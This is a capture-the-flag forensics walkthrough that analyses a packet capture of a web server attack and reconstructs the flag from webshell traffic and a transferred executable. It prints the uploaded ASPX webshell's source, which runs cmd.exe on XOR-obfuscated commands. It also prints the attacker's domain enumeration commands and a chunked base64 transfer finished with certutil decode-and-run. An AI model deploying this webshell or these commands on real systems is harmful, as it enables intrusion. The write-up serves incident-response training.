# EchoPulses CTF - Complete Solution Walkthrough

## 🎯 Challenge Goal
Find the flag by analyzing a network packet capture (pcap) of a web server attack.

---

## 📋 Table of Contents
1. [Initial Reconnaissance](#1-initial-reconnaissance)
2. [Identifying the Attack Vector](#2-identifying-the-attack-vector)
3. [Extracting the Webshell](#3-extracting-the-webshell)
4. [Understanding the Encryption](#4-understanding-the-encryption)
5. [Decoding Commands](#5-decoding-commands)
6. [Finding Flag Part 1](#6-finding-flag-part-1)
7. [Reconstructing the Malware](#7-reconstructing-the-malware)
8. [Finding Flag Part 2](#8-finding-flag-part-2)
9. [Final Flag Assembly](#9-final-flag-assembly)

---

## 1. Initial Reconnaissance

### Step 1.1: Understanding the PCAP File

First, I examined the basic properties of the capture:

```bash
capinfos WebServer.pcap
```

**Key Findings:**
- 1962 packets captured
- 880 seconds duration (about 15 minutes)
- Capture date: 2025-09-26

### Step 1.2: Identifying Network Conversations

```bash
tshark -r WebServer.pcap -q -z conv,ip
```

**Discovery:**
- Main conversation: `45.67.123.4 ↔ 192.168.216.173`
- 1852 packets between these IPs
- This is clearly the attacker (45.67.123.4) and victim (192.168.216.173)

### Step 1.3: HTTP Traffic Analysis

```bash
tshark -r WebServer.pcap -q -z http,tree
```

**Critical Observations:**
- 220 HTTP requests total
- **203 POST requests** (suspicious - likely attack traffic)
- Only 11 GET requests
- All responses were 200 OK (successful)

**Why this matters:** The high number of POST requests suggests data being sent TO the server, which is unusual for normal browsing. This could be:
- Form submissions
- File uploads
- Command execution (webshell)

---

## 2. Identifying the Attack Vector

### Step 2.1: Examining HTTP Requests

```bash
tshark -r WebServer.pcap -Y "http.request" -T fields -e frame.number -e http.request.method -e http.request.uri
```

**Attack Timeline Discovered:**
1. **Frame 7-16**: Normal browsing (Home.aspx, Login.aspx, Register.aspx)
2. **Frame 330**: User registration
3. **Frame 339-342**: Login
4. **Frame 362**: Upload to `/NotificationPortal/Send.aspx` ← **File upload!**
5. **Frame 395**: Another upload to same endpoint
6. **Frame 399**: GET request to `/NotificationPortal/Uploads/401.aspx` ← **Accessing uploaded file!**
7. **Frame 408+**: Repeated POST requests to `401.aspx` ← **Webshell execution!**

### Step 2.2: Understanding the Vulnerability

The pattern shows:
1. Attacker uploads a file via `Send.aspx`
2. File is stored in `/Uploads/` directory
3. Attacker can access and execute the uploaded file

**This is an Unrestricted File Upload vulnerability** leading to Remote Code Execution (RCE).

---

## 3. Extracting the Webshell

### Step 3.1: Extracting the First Upload (Frame 362)

```bash
# Extract the HTTP POST body
tshark -r WebServer.pcap -Y "frame.number == 362" -T fields -e http.file_data | xxd -r -p > frame362_upload.bin

# Check what was uploaded
grep -a "filename=" frame362_upload.bin
```

**Result:** `filename="osos.jpg"` - A JPEG image (likely a decoy/test)

### Step 3.2: Extracting the Second Upload (Frame 395)

```bash
# Extract second upload
tshark -r WebServer.pcap -Y "frame.number == 395" -T fields -e http.file_data | xxd -r -p > frame395_upload.bin

# Check filename
grep -a "filename=" frame395_upload.bin
```

**Result:** `filename="401.aspx"` - An ASP.NET page!

### Step 3.3: Extracting the Webshell Code

The upload is in multipart/form-data format. I needed to extract just the file content:

```bash
# Extract the ASPX content between boundaries
cat frame395_upload.bin | tr '\r' '\n' | awk '/filename="401.aspx"/{flag=1; next} /------WebKit/{flag=0} flag' | tail -n +3 > webshell_401.aspx
```

**Why this works:**
- `tr '\r' '\n'` - Converts Windows line endings to Unix
- `awk` - Finds content between the filename marker and the next boundary
- `tail -n +3` - Skips the Content-Type headers

**Webshell extracted!** Now I could analyze the code.

---

## 4. Understanding the Encryption

### Step 4.1: Analyzing the Webshell Source Code

Opening `webshell_401.aspx`, I found:

```csharp
// Authentication key (base64 encoded)
string xJ9 = "WTghY1AyenE=";

// Get parameters from POST request
string Vo2 = Request.Form["auth"];  // Authentication
string sp3 = Request.Form["data"];  // Command to execute

// Decode auth parameter
string W2a = Encoding.UTF8.GetString(Convert.FromBase64String(Vo2));

// XOR decrypt with key "zxc!"
string Iy4 = pX1z(W2a, "zxc!");

// Check if it matches the expected token
string N6x = Encoding.UTF8.GetString(Convert.FromBase64String(xJ9));
if (Iy4 != N6x) {
    Response.Write(Convert.ToBase64String(Encoding.UTF8.GetBytes("Unauthorized")));
    Response.End();
}

// Decode and decrypt the command
string rZm = Encoding.UTF8.GetString(Convert.FromBase64String(sp3));
string pYu = pX1z(rZm, "zxc!");  // XOR decrypt command

// Execute command
Process cLp = new Process();
cLp.StartInfo.FileName = "cmd.exe";
cLp.StartInfo.Arguments = "/c " + pYu;
// ... execute and capture output

// Encrypt response
string pZk = pX1z(oIx, "5eCuR3");  // XOR encrypt output
byte[] rawBytes = Encoding.UTF8.GetBytes(pZk);
Array.Reverse(rawBytes);  // Reverse the bytes
string tYu = Convert.ToBase64String(rawBytes);  // Base64 encode
Response.Write(tYu);  // Send encrypted response
```

### Step 4.2: Understanding the Encryption Scheme

**For Commands (Request):**
1. Command is XOR encrypted with key `"zxc!"`
2. Result is Base64 encoded
3. Sent as POST parameter `data`

**For Responses:**
1. Command output is XOR encrypted with key `"5eCuR3"`
2. Bytes are **reversed**
3. Result is Base64 encoded
4. Sent as HTTP response body

### Step 4.3: Understanding XOR Encryption

XOR is a simple encryption where each character is XORed with a key character:

```
plaintext[i] XOR key[i % key_length] = ciphertext[i]
```

**Example:**
- Plaintext: "A" (ASCII 65)
- Key: "z" (ASCII 122)
- Encrypted: 65 XOR 122 = 59 (character ";")

**Important:** XOR is **reversible** - XORing again with the same key decrypts:
- Ciphertext XOR Key = Plaintext

---

## 5. Decoding Commands

### Step 5.1: Building the Decoder

I created `decode_webshell.py` to reverse the encryption:

```python
import base64

def xor_decrypt(data, key):
    """XOR decrypt - same operation as encrypt"""
    result = []
    for i in range(len(data)):
        result.append(chr(ord(data[i]) ^ ord(key[i % len(key)])))
    return ''.join(result)

def decode_command(encoded_data):
    """Decode command from 'data' parameter"""
    # Step 1: Base64 decode
    decoded = base64.b64decode(encoded_data).decode('utf-8')
    # Step 2: XOR with "zxc!"
    command = xor_decrypt(decoded, "zxc!")
    return command

def decode_response(encoded_response):
    """Decode webshell response"""
    # Step 1: Base64 decode
    decoded_bytes = base64.b64decode(encoded_response)
    # Step 2: Reverse bytes
    reversed_bytes = bytes(reversed(decoded_bytes))
    # Step 3: XOR with "5eCuR3"
    reversed_str = reversed_bytes.decode('utf-8', errors='ignore')
    output = xor_decrypt(reversed_str, "5eCuR3")
    return output
```

### Step 5.2: Extracting All Commands from PCAP

```bash
# Extract all POST requests to the webshell
tshark -r WebServer.pcap \
  -Y "http.request.method == POST && http.request.uri contains \"401.aspx\"" \
  -T fields -e frame.number -e http.file_data
```

This gives us the hex-encoded POST body. We need to:

1. Convert hex to ASCII
2. Extract the `data=` parameter
3. URL decode it
4. Decode using our script

**Script: `extract_webshell_traffic.sh`**
```bash
tshark -r WebServer.pcap \
  -Y "http.request.method == POST && http.request.uri contains \"401.aspx\"" \
  -T fields -e frame.number -e http.file_data | \
while read frame_num hex_data; do
    # Convert hex to ASCII
    post_data=$(echo "$hex_data" | xxd -r -p)

    # Extract 'data' parameter value
    data_param=$(echo "$post_data" | grep -oP 'data=\K[^&]*' | head -1)

    # URL decode the parameter
    data_decoded=$(printf '%b' "${data_param//%/\\x}")

    # Decrypt the command
    command=$(python3 decode_webshell.py command "$data_decoded" 2>/dev/null)

    echo "Frame $frame_num: $command"
done > webshell_commands.txt
```

### Step 5.3: Results - 198 Commands Extracted!

```
Frame 408: whoami /all
Frame 416: echo flag{found_command1_ > flag1.txt
Frame 423: echo flag{found_command1_ > C:\ProgramData\flag1.txt
Frame 432: ipconfig /all
Frame 438: net group "domain computers" /domain
Frame 480: net group "domain admins" /domain
Frame 521: nltest /dclist:coreaxis.corp
Frame 526: ping -n 1 core-dc.coreaxis.corp
Frame 576-659: set /p=<base64_chunk> <nul >> C:\programdata\dns.txt (189 times!)
Frame 665: certutil -decode C:\programdata\dns.txt C:\programdata\dns.exe & C:\programdata\dns.exe
```

---

## 6. Finding Flag Part 1

### Step 6.1: Spotting the Obvious Clue

Looking at the commands, **Frame 416** immediately stood out:

```bash
echo flag{found_command1_ > flag1.txt
```

**This is the first part of the flag!**

But wait... it's incomplete! The flag doesn't end here.

### Step 6.2: Understanding the Hint

The flag says `found_command1_` which suggests:
- "found" = discovered via command execution
- "command1" = first command/part
- Trailing underscore = there's more to come!

This means there must be a **second part** somewhere.

---

## 7. Reconstructing the Malware

### Step 7.1: Understanding the File Transfer

Looking at frames 576-659, I saw **189 commands** doing this:

```bash
set /p=TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAA... <nul >> C:\programdata\dns.txt
```

**What's happening:**
- `set /p=` reads input (but with `<nul` it gets nothing, so it just echoes the text)
- The text is appended to `dns.txt`
- After 189 chunks, a full file is assembled

**The attacker is transferring a file in pieces!**

### Step 7.2: Recognizing Base64-Encoded PE File

The string starts with `TVqQ...` which is suspicious. Let me decode it:

```bash
echo "TVqQAAMAAAAEAAAA" | base64 -d | xxd
```

**Result:** `4d 5a 90 00...`

**That's `MZ`!** - The magic bytes for a Windows PE executable!

The attacker is transferring a Windows executable disguised as "dns.txt".

### Step 7.3: Reconstructing the Complete File

I extracted all the base64 chunks and concatenated them:

```bash
# Extract all "set /p=" commands
cat webshell_commands.txt | grep "set /p=" | \
  cut -d= -f2- | \
  sed 's/ <nul >> C:\\programdata\\dns.txt$//' | \
  sed 's/ <nul >> C:\\ProgramData\\dns.txt$//' > dns_base64_chunks.txt

# Concatenate all chunks (remove newlines)
cat dns_base64_chunks.txt | tr -d '\n' > dns.txt

# Decode base64 to binary
cat dns.txt | base64 -d > dns.exe
```

**Result:** `dns.exe` - 288,783 bytes!

### Step 7.4: Verifying the File

```bash
file dns.exe
```

**Output:** `PE32+ executable for MS Windows, x86-64, 10 sections`

Perfect! We have a valid Windows executable.

---

## 8. Finding Flag Part 2

### Step 8.1: Initial Search for "flag"

```bash
strings dns.exe | grep -i flag
```

**Result:** `.flag`

Interesting! That's not a normal PE section name. Standard sections are: `.text`, `.data`, `.rdata`, etc.

**This is a custom section - likely hiding the flag!**

### Step 8.2: Understanding PE File Structure

A Windows PE (Portable Executable) file has this structure:

```
[DOS Header]
  ├─ e_magic: "MZ" signature
  └─ e_lfanew: offset to PE header

[PE Header] (at e_lfanew offset)
  ├─ Signature: "PE\0\0"
  ├─ COFF Header: machine type, number of sections
  └─ Optional Header: entry point, image base, etc.

[Section Headers]
  ├─ .text (code)
  ├─ .data (initialized data)
  ├─ .rdata (read-only data)
  └─ .flag (custom section!) ← Our target!

[Section Data]
  └─ Raw bytes for each section
```

### Step 8.3: Parsing the PE File

I wrote a Python script to parse the PE structure:

```python
import struct

with open('dns.exe', 'rb') as f:
    # Read DOS header to find PE header offset
    f.seek(0x3c)  # e_lfanew is at offset 0x3C
    pe_offset = struct.unpack('<I', f.read(4))[0]

    # Read PE header
    f.seek(pe_offset)
    pe_sig = f.read(4)  # Should be "PE\0\0"

    # Read COFF header
    machine = struct.unpack('<H', f.read(2))[0]
    num_sections = struct.unpack('<H', f.read(2))[0]  # Number of sections

    # Skip to section headers
    f.read(12)  # timestamp, symbol table pointer, num symbols
    opt_hdr_size = struct.unpack('<H', f.read(2))[0]
    f.read(2)  # characteristics

    # Skip optional header
    f.seek(pe_offset + 24 + opt_hdr_size)

    # Read each section header (40 bytes each)
    for i in range(num_sections):
        section_name = f.read(8).rstrip(b'\x00').decode('ascii')
        virtual_size = struct.unpack('<I', f.read(4))[0]
        virtual_addr = struct.unpack('<I', f.read(4))[0]
        raw_size = struct.unpack('<I', f.read(4))[0]
        raw_offset = struct.unpack('<I', f.read(4))[0]
        f.read(16)  # skip rest

        print(f"{section_name}: RawSize={raw_size} RawOffset={raw_offset:#x}")

        if 'flag' in section_name.lower():
            # Found it! Read the section data
            pos = f.tell()
            f.seek(raw_offset)
            flag_data = f.read(raw_size)
            print(f"\n.flag section content: {flag_data[:100]}")
            f.seek(pos)
```

### Step 8.4: Extracting the .flag Section

**Output:**
```
.text: RawSize=8704 RawOffset=0x400
.data: RawSize=271872 RawOffset=0x2600
.rdata: RawSize=1024 RawOffset=0x44c00
.pdata: RawSize=1024 RawOffset=0x45000
.xdata: RawSize=1024 RawOffset=0x45400
.bss: RawSize=4096 RawOffset=0x4a000
.idata: RawSize=2560 RawOffset=0x45800
.CRT: RawSize=512 RawOffset=0x46200
.tls: RawSize=512 RawOffset=0x46400
.flag: RawSize=512 RawOffset=0x46600  ← Found it!

.flag section content: b'\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00YmVhY29uX2k5YWtqfQ==\x00\x00...'
```

### Step 8.5: Decoding the Flag

The `.flag` section contains: `YmVhY29uX2k5YWtqfQ==`

This looks like Base64! Let's decode it:

```bash
echo "YmVhY29uX2k5YWtqfQ==" | base64 -d
```

**Result:** `beacon_i9akj}`

🎉 **Found the second part of the flag!**

---

## 9. Final Flag Assembly

### Step 9.1: Combining the Parts

- **Part 1** (from command): `flag{found_command1_`
- **Part 2** (from malware): `beacon_i9akj}`

**Complete Flag:** `flag{found_command1_beacon_i9akj}`

### Step 9.2: Understanding the Flag Meaning

- `found_command1` = First part found via command execution
- `beacon` = Second part found in the beacon/malware
- `i9akj` = Random identifier for this CTF instance

The flag structure itself tells the story of how to solve the challenge! 🧩

---

## 🛠️ Tools Used

### Network Analysis
- **tshark/Wireshark** - PCAP analysis
- **capinfos** - PCAP file information

### File Extraction
- **xxd** - Hex dump and reverse
- **grep, awk, sed** - Text processing

### Decryption
- **Python** - Custom XOR decoder
- **base64** - Base64 encoding/decoding

### Binary Analysis
- **file** - File type identification
- **strings** - Extract printable strings
- **Python struct** - Parse binary data structures

### Scripting
- **Bash** - Automation scripts

---

## 🧠 Key Concepts Learned

### 1. Web Application Security
- **File Upload Vulnerabilities** - How unrestricted file uploads lead to RCE
- **Webshell Detection** - Identifying malicious uploaded files
- **POST Parameter Analysis** - Examining form data for malicious payloads

### 2. Cryptography
- **XOR Encryption** - Understanding symmetric encryption basics
- **Base64 Encoding** - Not encryption, just encoding
- **Byte Reversal** - Simple obfuscation technique

### 3. Network Forensics
- **Traffic Analysis** - Identifying attack patterns in network captures
- **Protocol Analysis** - Understanding HTTP request/response structure
- **Session Tracking** - Following attacker actions through packet captures

### 4. Malware Analysis
- **Staged Payloads** - Transferring malware in chunks to evade detection
- **PE File Structure** - Understanding Windows executable format
- **Custom Sections** - Hiding data in non-standard PE sections
- **Living off the Land** - Using `certutil.exe` for base64 decoding

### 5. Forensic Methodology
- **Timeline Analysis** - Reconstructing attack sequence
- **Indicator Extraction** - Identifying IOCs for threat hunting
- **Evidence Preservation** - Extracting and documenting artifacts

---

## 💡 Pro Tips for Similar Challenges

### 1. Start Broad, Then Narrow
- Begin with high-level statistics (`capinfos`, conversation analysis)
- Identify anomalies (unusual traffic patterns)
- Drill down into suspicious areas

### 2. Look for Patterns
- High POST request counts → Data exfiltration or command execution
- Repetitive commands → File transfer or data chunking
- Unusual file extensions in URLs → Webshells

### 3. Understand the Protocol
- Know HTTP structure (headers, parameters, multipart data)
- Understand encoding (URL encoding, Base64)
- Recognize encryption patterns (repeating values, character distribution)

### 4. Read the Code
- If you find a webshell, **read it carefully**
- Identify encryption keys and algorithms
- Look for hardcoded credentials or tokens

### 5. Automate Repetitive Tasks
- Write scripts for decryption/decoding
- Automate extraction of multiple packets
- Create reusable tools for future challenges

### 6. Follow the Data
- Track where data goes (file paths, registry keys)
- Follow command outputs to find next steps
- Reconstruct transferred files

### 7. Check Standard Hiding Spots
- PE sections (especially custom ones)
- Registry keys
- Alternate Data Streams (ADS)
- Compressed/encoded files
- Steganography in images

---

## 📚 Further Learning

### Recommended Tools to Master
1. **Wireshark** - GUI for packet analysis
2. **tshark** - Command-line packet analysis
3. **NetworkMiner** - Network forensics tool
4. **CyberChef** - Web-based encoding/decoding
5. **PE-bear** - PE file analyzer
6. **Ghidra/IDA** - Advanced reverse engineering

### Topics to Study
1. **Network Protocols** - HTTP, HTTPS, DNS, SMB
2. **Web Security** - OWASP Top 10, common vulnerabilities
3. **Cryptography Basics** - Symmetric vs asymmetric, hashing
4. **Malware Analysis** - Static and dynamic analysis techniques
5. **Windows Internals** - PE format, registry, processes
6. **Linux Forensics** - Log analysis, file systems

### Practice Platforms
- **HackTheBox** - Realistic penetration testing
- **TryHackMe** - Guided CTF challenges
- **picoCTF** - Beginner-friendly CTFs
- **CyberDefenders** - Blue team challenges

---

## ✅ Solution Checklist

If you encounter a similar challenge, use this checklist:

- [ ] Analyze PCAP basic info (capinfos, conversations)
- [ ] Identify HTTP traffic patterns
- [ ] Extract suspicious file uploads
- [ ] Analyze uploaded files (webshells, malware)
- [ ] Reverse any encryption/encoding in webshells
- [ ] Extract and decode all commands
- [ ] Look for flag keywords in command outputs
- [ ] Reconstruct any transferred files
- [ ] Analyze binary files for hidden data
- [ ] Check custom PE sections
- [ ] Search for encoded/encrypted flag parts
- [ ] Combine all flag pieces

---

## 🎯 Final Thoughts

This challenge demonstrated a realistic attack scenario:

1. **Initial Access** - File upload vulnerability
2. **Execution** - Webshell deployment
3. **Discovery** - System and domain enumeration
4. **Command & Control** - Malware beacon deployment

The flag was split between two stages of the attack:
- **Stage 1** - Early reconnaissance (command execution)
- **Stage 2** - Advanced persistence (malware deployment)

This forces analysts to fully investigate the entire attack chain, not just find a quick win. It's excellent training for real-world incident response!

---

**Challenge Solved:** `flag{found_command1_beacon_i9akj}` 🎉

**Created by:** Dubai Police Department CTF Team
**Solved by:** CTF Participant
**Date:** 2025-10-05

---

## 📞 Questions?

If anything is unclear or you want to dive deeper into any topic, feel free to ask! Happy hacking! 🚀
